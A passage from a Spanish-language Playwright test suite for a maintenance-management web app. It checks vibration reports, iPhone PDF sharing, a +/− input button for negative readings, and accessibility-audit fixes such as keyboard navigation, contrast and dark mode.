    check('Vibraciones Drycoolers: se guarda una fila por equipo en su propia hoja; la tabla, "Ver" (motor y ventilador por separado) y Variables lo muestran, y no se corta en el celular ni en el computador',
      /^Reporte VBD-0001(-\w+)? guardado: 3 equipos en ON y 11 en OFF\. Quedó sin llenar: COMPRESOR NX220 \(Ventilador — Punto 2, Ventilador — Punto 3 y Ventilador — Punto 4\)\.$/.test(r.guardado) && r.preguntas.length === 1
      && datos.length === 14 && new Set(datos.map(f => f.Codigo)).size === 1 && (fake.hoja(id1, 'LecturasVibraciones') || []).length < 2
      && de('COMPRESOR NX220').VibMotorP4Aceleracion === '2.4' && de('COMPRESOR NX220').VibVentiladorP1Velocidad === '0.5' && de('COMPRESOR NX220').VibP1Aceleracion === ''
      && de('DRYCOOLER 1 BOMBA 1').VibP2Aceleracion === '1.2' && de('BOMBA DE RECIRCULACION 1').VibP3Desplazamiento === '0.03' && de('COMPRESOR NX18').VibEstado === 'OFF'
      && r.tabla.length === 2 && /Equipos/.test(r.tabla[0]) && /3 equipos en ON y 11 en OFF/.test(r.tabla[1])
      && r.filasCompresor === 'Motor,Punto 1,Punto 2,Punto 3,Punto 4,Ventilador,Punto 1,Punto 2,Punto 3,Punto 4'
      && r.filasPdf === '2,2,2,2,2,2,2' && r.variables?.equipos === 14 && r.variables.bomba === 12 && r.variables.compresor.length === 24 && r.variables.compresor[12] === 'Ventilador — Punto 1 — Aceleración A [m/s²]'
      && r.otrasSedes && /^Cumplimiento semanal — Vibraciones Drycoolers Se mide los martes/.test(r.cumplimiento)
      && !cortes[360] && !cortes[1366] && errs.length === 0 && r.avisos.length === 0,
      { guardado: r.guardado, preguntas: r.preguntas, tabla: r.tabla, filasCompresor: r.filasCompresor, filasPdf: r.filasPdf, variables: r.variables, cumplimiento: r.cumplimiento, cortes, n: datos.length, nx220: de('COMPRESOR NX220'), errs: errs.slice(0, 2), avisos: r.avisos });
    await ctx.close();
  }
  {
    // iPhone: en la app instalada Safari no imprime, y "Descargar PDF" de la
    // entrega de turno no hacía nada. Ahí el PDF se arma en la app y se
    // entrega con "Compartir" (o como descarga), con la CSP de la app.
    const ctx = await b.newContext({ viewport: { width: 390, height: 844 }, deviceScaleFactor: 2, isMobile: true, hasTouch: true, serviceWorkers: 'block',
      userAgent: 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1' });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    let sinLibreria = true;
    await ctx.route('**/vendor/html2pdf-*', r => sinLibreria ? r.fulfill({ status: 404, body: '' }) : r.continue());
    const p = await ctx.newPage();
    const errs = [], csp = [];
    p.on('pageerror', e => errs.push(String(e)));
    p.on('console', m => { if (/Content Security Policy/.test(m.text())) csp.push(m.text().slice(0, 200)); });
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    await p.evaluate(() => {
      document.getElementById('loginOverlay')?.remove(); // con la sesión ya abierta
      window._alertas = []; window.alert = m => window._alertas.push(String(m));
      window._compartido = [];
      operacionActual = 'zipaquira'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      allEntregasTurno = [{ Codigo: 'ET-0007', Fecha: '2026-12-10', TurnoNombre: 'Mañana', EntregadoPor: 'Operario Uno', RecibidoPor: 'Operario Dos',
        CA1: 'Operando', CA2: 'Respaldo', CB1: 'Operando', NovedadesTurno: 'Sin novedad en la sala', FechaRegistro: new Date().toISOString(), Estado: 'Activo' }];
    });
    const boton = '.visor-doc [data-accion="imprimir"]';
    const textoBoton = () => p.evaluate(s => { const b = document.querySelector(s); return b ? b.textContent + (b.disabled ? ' (inactivo)' : '') : ''; }, boton);
    const r = {};
    // 1) Sin conexión la primera vez: no se pudo preparar, lo dice y el botón ofrece reintentar.
    await p.evaluate(() => exportarEntregaTurnoPDF('ET-0007'));
    r.preparando = await textoBoton();
    await p.waitForFunction(s => document.querySelector(s)?.textContent === 'Reintentar PDF', boton, { timeout: 15000 });
    r.reintentar = await textoBoton();
    r.alertaFallo = await p.evaluate(() => window._alertas.slice());
    // 2) Con la librería: el reintento arma el PDF y el botón lo entrega con "Compartir".
    sinLibreria = false;
    await p.evaluate(() => {
      navigator.canShare = d => !!(d && d.files && d.files.length);
      navigator.share = async d => { const f = d.files[0]; window._compartido.push({ nombre: f.name, tipo: f.type, tam: f.size, inicio: await f.slice(0, 5).text(), texto: d.text }); };
    });
    await p.tap(boton);
    await p.waitForFunction(s => document.querySelector(s)?.textContent === 'Descargar PDF' && !document.querySelector(s).disabled, boton, { timeout: 30000 });
    await p.tap(boton);
    await p.waitForFunction(() => window._compartido.length > 0, null, { timeout: 10000 });
    r.compartido = await p.evaluate(() => window._compartido.slice());
    await p.evaluate(() => document.querySelector('.visor-doc [data-accion="cerrar"]').click());
    // Un PDF sin mensaje se comparte solo con el archivo.
    r.sinMensaje = await p.evaluate(async () => {
      const antes = window._compartido.length;
      await _entregarPdf(new File(['%PDF-1.4'], 'Orden OT-0001.pdf', { type: 'application/pdf' }));
      return window._compartido.slice(antes).map(c => c.nombre + ' | ' + c.texto);
    });
    // 3) Un celular que no comparte archivos: el PDF sale como descarga.
    await p.evaluate(() => { navigator.canShare = () => false; });
    await p.evaluate(() => exportarEntregaTurnoPDF('ET-0007'));
    await p.waitForFunction(s => document.querySelector(s)?.textContent === 'Descargar PDF' && !document.querySelector(s).disabled, boton, { timeout: 30000 });
    const [descarga] = await Promise.all([p.waitForEvent('download', { timeout: 10000 }), p.tap(boton)]);
    const ruta = await descarga.path();
    const bytes = require('fs').readFileSync(ruta);
    r.descarga = { nombre: descarga.suggestedFilename(), inicio: bytes.slice(0, 5).toString(), tam: bytes.length };
    r.alertas = await p.evaluate(() => window._alertas.length);
    // 4) En un computador (o Android) sigue la impresión de siempre.
    r.otros = await p.evaluate(() => {
      const ua = Object.getOwnPropertyDescriptor(Navigator.prototype, 'userAgent');
      Object.defineProperty(navigator, 'userAgent', { get: () => 'Mozilla/5.0 (Linux; Android 14; Pixel 7) AppleWebKit/537.36 Chrome/120 Mobile Safari/537.36', configurable: true });
      const android = _esIPhoneOIPad();
      Object.defineProperty(navigator, 'userAgent', ua);
      return { android, iphone: _esIPhoneOIPad() };
    });
    check('iPhone: "Descargar PDF" del visor arma el PDF en la app (sin conexión la primera vez lo dice y ofrece reintentar)',
      r.preparando === 'Preparando PDF… (inactivo)' && r.reintentar === 'Reintentar PDF' && r.alertaFallo.length === 1 && /No se pudo preparar el PDF/.test(r.alertaFallo[0]),
      { preparando: r.preparando, reintentar: r.reintentar, alertas: r.alertaFallo });
    check('iPhone: el PDF de la entrega de turno se entrega con "Compartir" (un PDF de verdad, con el nombre del documento) o, si no se puede compartir, como descarga',
      r.compartido.length === 1 && r.compartido[0].nombre === 'Entrega de Turno - ET-0007.pdf' && r.compartido[0].tipo === 'application/pdf'
      && r.compartido[0].inicio === '%PDF-' && r.compartido[0].tam > 5000
      && r.descarga.nombre === 'Entrega de Turno - ET-0007.pdf' && r.descarga.inicio === '%PDF-' && r.descarga.tam > 5000 && r.alertas === 1
      && r.otros.iphone && !r.otros.android, { compartido: r.compartido, descarga: r.descarga, alertas: r.alertas, otros: r.otros });
    check('iPhone: la entrega de turno se comparte con su resumen (código, sede, turno, día, quién entrega y recibe, novedades); un PDF sin mensaje, solo con el archivo',
      r.compartido[0].texto === 'Entrega de turno ET-0007 · O-I ZIPAQUIRA\nMañana · Jueves 10/12/2026\nEntrega: Operario Uno · Recibe: Operario Dos\nNovedades: Sin novedad en la sala'
      && JSON.stringify(r.sinMensaje) === JSON.stringify(['Orden OT-0001.pdf | undefined']),
      { conMensaje: r.compartido[0].texto, sinMensaje: r.sinMensaje });
    check('iPhone: el PDF se arma sin errores de JS ni bloqueos de la CSP', errs.length === 0 && csp.length === 0, { errs: errs.slice(0, 3), csp: csp.slice(0, 3) });
    await ctx.close();
  }
  {
    // El teclado numérico del iPhone no trae el signo menos: las variables que
    // pueden ser negativas (PDT, punto de rocío, vacío) llevan un botón +/−.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove(); // con la sesión ya abierta
      window.alert = () => {};
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      await showPanel('cronograma'); await espera(600);
      cronMostrarSubTab('compresores'); await espera(600);
      document.getElementById('rc_compresor').value = 'Compresor de Baja Presión #1'; _actualizarCamposMedicionesCompresor();
      document.getElementById('rc_pdtFiltroAire').scrollIntoView({ block: 'center' });
    });
    const signo = '#rc_pdtFiltroAire + .btn-signo';
    const estado = () => p.evaluate(() => { const el = document.getElementById('rc_pdtFiltroAire');
      return { valor: el.value, rojo: el.closest('.field').classList.contains('fuera-de-rango'), foco: document.activeElement === el }; });
    const r = { boton: await p.evaluate(() => ({
      pdt: !!document.querySelector('#rc_pdtFiltroAire + .btn-signo'), corriente: !!document.querySelector('#rc_corrienteMotor + .btn-signo'),
      teclado: document.getElementById('rc_pdtFiltroAire').getAttribute('inputmode'),
      nombre: document.querySelector('#rc_pdtFiltroAire + .btn-signo')?.getAttribute('aria-label') })) };
    await p.click(signo); r.vacio = await estado();
    await p.type('#rc_pdtFiltroAire', '7'); r.escrito = await estado();
    await p.click(signo); r.positivo = await estado();
    await p.click(signo); r.negativo = await estado();
    r.otros = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      operacionActual = 'zipaquira2'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      Object.keys(_cacheEncabezadosHoja).forEach(k => delete _cacheEncabezadosHoja[k]); _hojasExistentesCache = null;
      await inicializarPanelCronograma(); cronMostrarSubTab('z2sec'); await espera(400);
      document.getElementById('z2sec_equipo').value = 'Secador Kaeser 2'; _lecturaFormatoCambioEquipo('z2sec');
      const conSigno = sel => !!document.querySelector(sel + ' + .btn-signo');
      const out = { rocio: conSigno('#z2sec_SecPuntoRocio'), aire: conSigno('#z2sec_SecTempEntradaAire') };
      cronMostrarSubTab('z2vac'); await espera(400);
      document.getElementById('z2vac_equipo').value = 'BOMBA DE VACIO IR 6'; _lecturaFormatoCambioEquipo('z2vac');
      Object.assign(out, { vacio: conSigno('#z2vac_BvacFiltroVacio'), aceite: conSigno('#z2vac_BvacPresionAceite') });
      out.reglas = [_admiteNegativo({ label: 'Horas de vacío' }), _admiteNegativo({ label: 'Vacío tanque de aceite' }), _admiteNegativo({ label: 'X', hint: 'Normal: -30 a 20' }),
        _admiteNegativo({ label: 'X', negativo: true }), _admiteNegativo({ label: 'Temperatura [°C]', hint: 'Normal: 20–50' })].join();
      // Las Pneumofore: su presión de vacío es absoluta, sin el botón +/−.
      document.getElementById('z2vac_equipo').value = 'BOMBA DE VACIO PNEUMOFORE 1'; _lecturaFormatoCambioEquipo('z2vac');
      out.pneumofore = { etiquetas: [...document.querySelectorAll('#z2vac_campos label')].map(l => l.textContent.trim()).join(','),
        formato: document.getElementById('z2vac_formato').textContent, signo: !!document.querySelector('#z2vac_campos .btn-signo') };
      out.ir8 = EQUIPOS_ZIPAQUIRA2['Bombas de Vacío'].includes('BOMBA DE VACIO IR 8') && !EQUIPOS_ZIPAQUIRA2['Bombas de Vacío'].some(e => /SULLAIR 8/.test(e))
        && _formatoDeLectura(_pestanaFormato('z2vac'), 'BOMBA DE VACIO IR 8').titulo === 'Bomba de vacío';
      return out;
    });
    // La coma decimal (el teclado numérico del iPhone en español no trae punto) se vuelve punto al escribir.
    await p.click('#z2vac_BvacPresionAbsolutaVacio');
    await p.keyboard.type('0,2');
    r.coma = await p.evaluate(() => document.getElementById('z2vac_BvacPresionAbsolutaVacio').value);
    await p.evaluate(() => { document.getElementById('cronSub-compresores') && cronMostrarSubTab('compresores'); });
    check('Signo menos en el celular: la PDT (de -10 a -5) lleva el botón +/− junto al teclado numérico, y la corriente del motor no',
      r.boton.pdt && !r.boton.corriente && r.boton.teclado === 'decimal' && /Cambiar a positivo o negativo: PDT/.test(r.boton.nombre), r.boton);
    check('Signo menos en el celular: +/− con el campo vacío deja el "-" para seguir digitando, cambia el signo de lo escrito, deja el cursor en el campo y pone al día la marca de fuera de rango',
      r.vacio.valor === '-' && r.vacio.foco && r.escrito.valor === '-7' && r.positivo.valor === '7' && r.positivo.rojo && r.positivo.foco
      && r.negativo.valor === '-7' && !r.negativo.rojo, { vacio: r.vacio, escrito: r.escrito, positivo: r.positivo, negativo: r.negativo });
    check('Signo menos en el celular: también en el punto de rocío de los secadores y el filtro de vacío de las bombas de Zipaquirá 2 (no en las demás); "Horas de vacío" no lo lleva',
      r.otros.rocio && !r.otros.aire && r.otros.vacio && !r.otros.aceite && r.otros.reglas === 'false,true,true,true,false', r.otros);
    check('Bombas de vacío de Zipaquirá 2: las Pneumofore con sus tres variables (presión absoluta, sin +/−); la 8 es IR; la coma decimal se vuelve punto al escribir',
      r.otros.pneumofore.etiquetas === 'Presión absoluta de vacío [mbar],Diferencial del filtro de admisión [bar],Temperatura de aceite [°C]'
      && /Bomba de vacío Pneumofore \(3 variables\)/.test(r.otros.pneumofore.formato) && !r.otros.pneumofore.signo && r.otros.ir8 && r.coma === '0.2',
      { pneumofore: r.otros.pneumofore, ir8: r.otros.ir8, coma: r.coma });
    check('Signo menos en el celular: sin errores de JS', errs.length === 0, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Auditoría de accesibilidad (diciembre de 2026), los cinco de "Hacer
    // primero": menú con teclado (A1), contraste del modo oscuro (A2), gris
    // de los PDF (A3), región principal, salto y títulos (A4) y modo oscuro
    // que sigue al teléfono (C1).
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    await p.setViewportSize({ width: 1366, height: 800 });
    const r = {};
    r.ingreso = await p.evaluate(() => ({ h1: document.querySelector('#loginOverlay h1')?.textContent.trim(), region: document.querySelector('.login-tarjeta')?.getAttribute('role') }));
    await p.evaluate(async () => {
      document.getElementById('loginOverlay')?.remove();
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      _aplicarRolUI(); renderSidebarOperaciones(); await showPanel('inicio');
    });
    // A4: región principal, salto al contenido y títulos de nivel 1
    r.estructura = await p.evaluate(() => ({
      main: document.querySelectorAll('main').length, idMain: document.querySelector('main')?.id,
      paneles: [...document.querySelectorAll('.panel')].filter(x => !x.closest('main')).map(x => x.id),
      titulos: document.querySelectorAll('h1.seccion-titulo').length, titulosH2: document.querySelectorAll('h2.seccion-titulo').length,
      primero: document.body.querySelector('button, a[href], [tabindex="0"]')?.textContent.trim(),
    }));
    await p.keyboard.press('Tab');
    r.primerTab = await p.evaluate(() => document.activeElement.textContent.trim());
    await p.evaluate(() => showPanel('nueva'));
    await p.evaluate(() => document.querySelector('.saltar-contenido').focus());
    await p.keyboard.press('Enter');
    r.salto = await p.evaluate(() => ({ foco: document.activeElement.tagName + ':' + document.activeElement.textContent.trim(), enMain: !!document.activeElement.closest('main') }));
    // A1: el menú con el teclado
    r.menu = await p.evaluate(() => {
      const filas = [...document.querySelectorAll('#sidebarOperaciones [data-onclick]')];
      return { filas: filas.length, sinBoton: filas.filter(el => el.tagName !== 'BUTTON' && (el.getAttribute('role') !== 'button' || el.tabIndex !== 0)).length,
        actual: document.querySelector('#sidebarOperaciones [aria-current="page"]')?.textContent.trim(),
        sede: document.querySelector('#sidebarOperaciones [aria-current="true"]')?.textContent.trim() };
    });
    await p.evaluate(() => [...document.querySelectorAll('#sidebarOperaciones button')].find(el => el.textContent.trim() === 'Pendientes').focus());
    await p.keyboard.press('Enter');
    r.enter = await p.evaluate(() => ({ panel: document.querySelector('.panel.active')?.id, actual: document.querySelector('#sidebarOperaciones [aria-current="page"]')?.textContent.trim() }));
    await p.evaluate(() => document.querySelector('#sidebarOperaciones [data-grupo="herramientas"][aria-expanded]').focus());
    const expandido = () => p.evaluate(() => document.querySelector('#sidebarOperaciones [data-grupo="herramientas"][aria-expanded]').getAttribute('aria-expanded'));
    r.grupoAntes = await expandido();
    await p.keyboard.press(' ');
    r.grupo = { despues: await expandido(), foco: await p.evaluate(() => document.activeElement.getAttribute('data-grupo')) };
    await p.evaluate(() => toggleSidebarMovil(false)); await p.waitForTimeout(400);
    r.plegado = await p.evaluate(() => getComputedStyle(document.getElementById('sidebarOperaciones')).visibility);
    await p.evaluate(() => toggleSidebarMovil(true)); await p.waitForTimeout(400);
    // A2 y A3: contraste en oscuro y gris de los PDF
    r.contraste = await p.evaluate(() => {
      const rgb = c => (c.match(/\d+(\.\d+)?/g) || []).slice(0, 3).map(Number);
      const lum = c => { const [r, g, b] = rgb(c).map(v => { v /= 255; return v <= 0.03928 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4; }); return 0.2126 * r + 0.7152 * g + 0.0722 * b; };
      const razon = (a, b) => { const [x, y] = [lum(a), lum(b)].sort((m, n) => n - m); return Math.round((x + 0.05) / (y + 0.05) * 100) / 100; };
      const colorDe = valor => { const e = document.createElement('span'); e.style.color = valor; document.body.appendChild(e); const c = getComputedStyle(e).color; e.remove(); return c; };
      const prueba = (html, fondo) => { const d = document.createElement('div'); d.innerHTML = html; document.getElementById('contenido').appendChild(d);
        const el = d.firstElementChild; const s = getComputedStyle(el); const v = razon(s.color, fondo ? colorDe(fondo) : s.backgroundColor); d.remove(); return v; };
      const out = {};
      for (const tema of ['light', 'dark']) {
        document.documentElement.setAttribute('data-theme', tema);
        out[tema] = {
          titulo: prueba('<h1 class="seccion-titulo">Título</h1>', 'var(--bg)'),
          tituloSobreActivo: prueba('<span style="color:var(--brand)">x</span>', 'var(--brand-light)'),
          pestanaActiva: prueba('<button class="inv-subtab active">Pestaña</button>'),
          peligro: prueba('<button class="btn btn-peligro">Eliminar</button>'),
          // E1: los indicadores van en el azul de la marca; urgentes, en rojo.
          costos: [prueba('<div class="kpi-val">$ 0</div>', 'var(--surface)'), prueba('<div class="kpi-val" style="color:var(--estado-peligro-tx)">3</div>', 'var(--surface)')],
          // El botón principal: el blanco sobre el color con que empieza su degradado.
          principal: prueba('<button class="btn btn-primary">Guardar</button>', tema === 'dark' ? '#2b6f9e' : '#016a93'),
        };
      }
      document.documentElement.setAttribute('data-theme', 'light');
      out.papel = /--text3:#6b7079/.test(CSS_PALETA_PAPEL) && /--brand-fondo:#02457A/.test(CSS_PALETA_PAPEL);
      return out;
    });
    await ctx.close();
    // C1: el modo oscuro sigue al teléfono
    const ctxO = await b.newContext({ colorScheme: 'dark' });
    const po = await ctxO.newPage();
    await po.goto(BASE, { waitUntil: 'load' }); await po.waitForTimeout(400);
    const tema = () => po.evaluate(() => ({ tema: document.documentElement.getAttribute('data-theme'), guardado: localStorage.getItem('tema') }));
    r.auto = { abre: await tema() };
    await po.evaluate(() => alternarTema()); r.auto.contrario = await tema();
    await po.evaluate(() => alternarTema()); r.auto.vuelve = await tema();
    await po.emulateMedia({ colorScheme: 'light' });
    await po.waitForFunction(() => document.documentElement.getAttribute('data-theme') === 'light', null, { timeout: 5000 }).catch(() => {}); r.auto.telefonoClaro = await tema();
    await po.evaluate(() => alternarTema()); r.auto.elegido = await tema();
    await po.emulateMedia({ colorScheme: 'dark' }); await po.waitForTimeout(200); r.auto.respeta = await tema();
    await po.reload({ waitUntil: 'load' }); await po.waitForTimeout(300); r.auto.recarga = await tema();
    await ctxO.close();
    check('Accesibilidad A4: una región principal con todos los paneles, "Saltar al contenido" es lo primero con Tab y lleva al título de la pantalla; los títulos de pantalla e ingreso son de nivel 1',
      r.estructura.main === 1 && r.estructura.idMain === 'contenido' && !r.estructura.paneles.length && r.estructura.titulos >= 14 && r.estructura.titulosH2 === 0
      && r.primerTab === 'Saltar al contenido' && r.salto.foco === 'H1:Nueva orden de trabajo' && r.salto.enMain
      && r.ingreso.h1 === 'Sistema Integral de Gestión' && r.ingreso.region === 'region', { estructura: r.estructura, primerTab: r.primerTab, salto: r.salto, ingreso: r.ingreso });
    check('Accesibilidad A1: cada fila del menú se alcanza con Tab y es un botón; Enter abre la sección, Espacio despliega un grupo y el foco se queda en él; la abierta se marca; plegado no se puede recorrer',
      r.menu.filas > 15 && r.menu.sinBoton === 0 && r.menu.actual === 'Nueva Orden' && r.menu.sede === 'O-I ZIPAQUIRA Cambiar de sede'
      && r.enter.panel === 'panel-pendientes' && r.enter.actual === 'Pendientes'
      && r.grupoAntes !== r.grupo.despues && r.grupo.foco === 'herramientas' && r.plegado === 'hidden', { menu: r.menu, enter: r.enter, grupoAntes: r.grupoAntes, grupo: r.grupo, plegado: r.plegado });
    const ok45 = v => v >= 4.5;
    check('Accesibilidad A2 y A3: en claro y en oscuro, títulos, pestaña activa, botón de borrar, indicadores del Dashboard y botón principal con contraste de 4,5:1 o más; los PDF con el gris legible',
      ['light', 'dark'].every(t => ok45(r.contraste[t].titulo) && ok45(r.contraste[t].tituloSobreActivo) && ok45(r.contraste[t].pestanaActiva) && ok45(r.contraste[t].peligro) && r.contraste[t].costos.every(ok45) && ok45(r.contraste[t].principal))
      && r.contraste.papel, r.contraste);
    check('Accesibilidad C1: sin elección abre con el tema del teléfono y lo sigue si cambia; elegir el contrario se recuerda y volver al del teléfono deja el automático',
      r.auto.abre.tema === 'dark' && r.auto.abre.guardado === null && r.auto.contrario.tema === 'light' && r.auto.contrario.guardado === 'light'
      && r.auto.vuelve.tema === 'dark' && r.auto.vuelve.guardado === null && r.auto.telefonoClaro.tema === 'light'
      && r.auto.elegido.tema === 'dark' && r.auto.elegido.guardado === 'dark' && r.auto.respeta.tema === 'dark' && r.auto.recarga.tema === 'dark', r.auto);
    check('Accesibilidad: sin errores de JS', errs.length === 0, errs.slice(0, 3));
  }
  {
    // Cierre de la auditoría (diciembre de 2026): foco de los campos (A5),
    // encabezados de tabla con texto (A6), casillas de 24 px (A7), letra del
    // sistema (E4), escala de letra y etiquetas en tipo oración (E3),
    // indicadores en un solo color (E1), gráficas vacías con su mensaje (E6),
    // filas de pestañas que abren en la primera (C2) y el avance del reporte
    // de compresores (C3).
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    await p.setViewportSize({ width: 1366, height: 800 });
    const entrar = () => p.evaluate(async () => {
      document.getElementById('loginOverlay')?.remove();
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      _aplicarRolUI(); renderSidebarOperaciones(); await showPanel('nueva');
    });
    // La pantalla de ingreso y la barra de arriba también van en la escala
    await p.waitForSelector('#loginTitulo');
    const ingreso = await p.evaluate(() => [...new Set([...document.querySelectorAll('#loginOverlay *, .app-header *')]
      .filter(el => el.offsetWidth && [...el.childNodes].some(n => n.nodeType === 3 && n.textContent.trim())).map(el => parseFloat(getComputedStyle(el).fontSize)))].sort((a, b) => a - b));
    await entrar();
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const cs = el => getComputedStyle(el), out = {};
      const tamanos = panel => [...new Set([...document.querySelectorAll(panel + ' *')].filter(el => el.offsetWidth && [...el.childNodes].some(n => n.nodeType === 3 && n.textContent.trim()))
        .map(el => parseFloat(cs(el).fontSize)))].sort((a, b) => a - b);
      out.letra = cs(document.body).fontFamily.split(',')[0].trim();
      const etiqueta = document.querySelector('#panel-nueva .field label'), cab = document.querySelector('#panel-nueva .card-head');
      out.etiqueta = cs(etiqueta).textTransform + ' ' + cs(etiqueta).fontSize;
      out.titulo = cs(cab).textTransform + ' ' + cs(cab).fontSize + ' ' + cab.textContent.trim();
      out.tamNueva = tamanos('#panel-nueva');
      out.encabezadosVacios = [...document.querySelectorAll('th')].filter(th => !th.textContent.trim()).map(th => th.closest('table')?.closest('[id]')?.id);
      const campo = document.querySelector('#panel-nueva .field input'); campo.focus(); await espera(300);
      out.foco = cs(campo).boxShadow;
      // Dashboard sin órdenes y con una urgente
      allOrdenes = [];
      await showPanel('dashboard'); await cargarDashboard();
      out.kpis = [...new Set([...document.querySelectorAll('#panel-dashboard .kpi-card')].map(k => cs(k).borderTopColor))];
      out.vacias = [...document.querySelectorAll('#panel-dashboard .grafica-vacia')].map(x => x.textContent);
      out.lienzosOcultos = [...document.querySelectorAll('#panel-dashboard canvas')].filter(c => c.hidden).length;
      allOrdenes = [{ NumeroOrden: 'OT-0001', Estado: 'Pendiente', Prioridad: 'Urgente', TipoMantenimiento: 'Correctivo', FechaCreacion: '2026-12-01', Equipo: 'JOY 2' }];
      await cargarDashboard();
      const urg = document.getElementById('kpi_urgentes').closest('.kpi-card');
      out.urgente = urg.classList.contains('kpi-peligro') && cs(urg).borderTopColor !== out.kpis[0];
      out.vaciasConOrden = [...document.querySelectorAll('#panel-dashboard .grafica-vacia')].map(x => x.parentElement.querySelector('canvas').id);
      out.tamDashboard = tamanos('#panel-dashboard');
      // C3: el avance del reporte de compresores
      await showPanel('cronograma'); await espera(500); cronMostrarSubTab('compresores'); await espera(300);
      document.getElementById('rc_compresor').value = 'Compresor de Baja Presión #1'; _actualizarCamposMedicionesCompresor();
      const cont = document.getElementById('rc_camposMediciones'), campos = _camposDelAvance(cont);
      out.avance = [cont.querySelector('.avance-texto').textContent];
      campos[0].value = '80'; campos[0].dispatchEvent(new Event('input', { bubbles: true }));
      out.avance.push(cont.querySelector('.avance-texto').textContent);
      campos.forEach(el => { if (el.tagName === 'SELECT') el.selectedIndex = el.options.length > 1 ? 1 : 0; else el.value = '1'; });
      cont.dispatchEvent(new Event('change', { bubbles: true }));
      out.avance.push(cont.querySelector('.avance-texto').textContent, cont.querySelector('.avance-formulario').classList.contains('completo'));
      out.avanceFijo = cs(cont.querySelector('.avance-formulario')).position + ' ' + cs(cont.closest('.card')).overflow;
      return out;
    });
    // En el celular: las filas de pestañas y las casillas de las actividades
    await p.setViewportSize({ width: 390, height: 844 });
    const m = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      cronMostrarSubTab('temporal'); await espera(400);
      const casilla = document.querySelector('.casilla-toque input');
      const medidaCasilla = casilla ? Math.round(casilla.getBoundingClientRect().width) + 'x' + Math.round(casilla.getBoundingClientRect().height) : 'sin casillas';
      // Las pantallas con muchas pestañas tienen portada: la fila que se
      // desliza queda en las que tienen pocas, como el Empalme.
      operacionActual = 'zipaquira2'; showPanel('empalme'); await espera(300);
      const fila = document.querySelector('#panel-empalme .subtabs');
      return { inicio: fila.scrollLeft, clases: [...fila.classList].filter(c => c.startsWith('mas-')).join(','),
        flecha: getComputedStyle(fila, '::after').content, texto: parseFloat(getComputedStyle(document.querySelector('[id^="cronTexto_"]')).fontSize), pestana: parseFloat(getComputedStyle(fila.querySelector('.inv-subtab')).fontSize),
        casilla: medidaCasilla,
        ancho: document.documentElement.scrollWidth, indicador: getComputedStyle(document.getElementById('storageIndicator')).fontSize };
    });
    await ctx.close();
    const escala = l => l.length && l.every(t => [12, 14, 16, 20, 24].includes(t));
    check('Auditoría (cierre) E3 y E4: letra del sistema; etiquetas y títulos de tarjeta en tipo oración; en el ingreso, la barra de arriba, Nueva orden y el Dashboard solo los tamaños de la escala (12, 14, 16, 20 y 24 px)',
      r.letra === 'system-ui' && r.etiqueta === 'none 14px' && /^none 16px Identificación de la orden$/.test(r.titulo) && escala(r.tamNueva) && escala(r.tamDashboard) && escala(ingreso),
      { letra: r.letra, etiqueta: r.etiqueta, titulo: r.titulo, nueva: r.tamNueva, dashboard: r.tamDashboard, ingreso });
    check('Auditoría (cierre) A5 y A6: el campo enfocado lleva un halo sólido de 2 px; ningún encabezado de tabla queda sin texto',
      /0px 0px 0px 2px/.test(r.foco) && !/0\.12\)/.test(r.foco) && r.encabezadosVacios.length === 0, { foco: r.foco, vacios: r.encabezadosVacios });
    check('Auditoría (cierre) E1 y E6: los 7 indicadores en un solo color y "Urgentes" en rojo cuando hay alguna; sin órdenes, cada gráfica dice por qué está vacía; con una orden sin costos, solo las de costos',
      r.kpis.length === 1 && r.urgente && r.vacias.length === 6 && r.lienzosOcultos === 6 && r.vacias.includes('Todavía no hay órdenes en este período.')
      && JSON.stringify(r.vaciasConOrden.sort()) === JSON.stringify(['chartCostoEquipo', 'chartCostoRep', 'chartCostoTipo']),
      { kpis: r.kpis, urgente: r.urgente, vacias: r.vacias, ocultos: r.lienzosOcultos, conOrden: r.vaciasConOrden });
    check('Auditoría (cierre) C3: el reporte de compresores lleva el avance ("0 de 39 variables"), fijo arriba, que sube al digitar y se marca completo',
      r.avance[0] === '0 de 39 variables' && r.avance[1] === '1 de 39 variables' && r.avance[2] === 'Las 39 variables están digitadas' && r.avance[3] === true
      && r.avanceFijo === 'sticky clip', { avance: r.avance, fijo: r.avanceFijo });
